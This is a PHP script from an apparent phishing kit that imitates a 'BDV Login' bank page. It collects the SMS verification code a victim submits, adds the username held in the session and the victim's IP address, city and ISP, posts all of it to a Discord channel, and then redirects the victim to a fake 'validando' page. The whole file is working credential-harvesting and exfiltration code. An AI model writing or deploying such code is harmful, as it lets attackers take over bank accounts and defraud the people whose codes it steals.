<?php
error_reporting(0);
require 'config.php';
session_start();

$sms    = isset($_POST['sms']) ? trim($_POST['sms']) : '';
$nombre = isset($_SESSION['nombre']) ? $_SESSION['nombre'] : 'Desconocido';
$ip     = get_real_ip();
$loc    = get_location($ip);

if (!empty($sms)) {
    enviarADiscord("📲 BDV Login — Código SMS", [
        "👤 Usuario"   => "``$nombre``",
        "💬 Código"    => "``$sms``",
        "📍 Ciudad"    => "``{$loc['linea']}``",
        "🌐 IP"        => "``{$loc['ip']}``",
        "📡 Proveedor" => "``{$loc['isp']}``",
    ]);
}

header('Location: validando.html');
exit();
?>
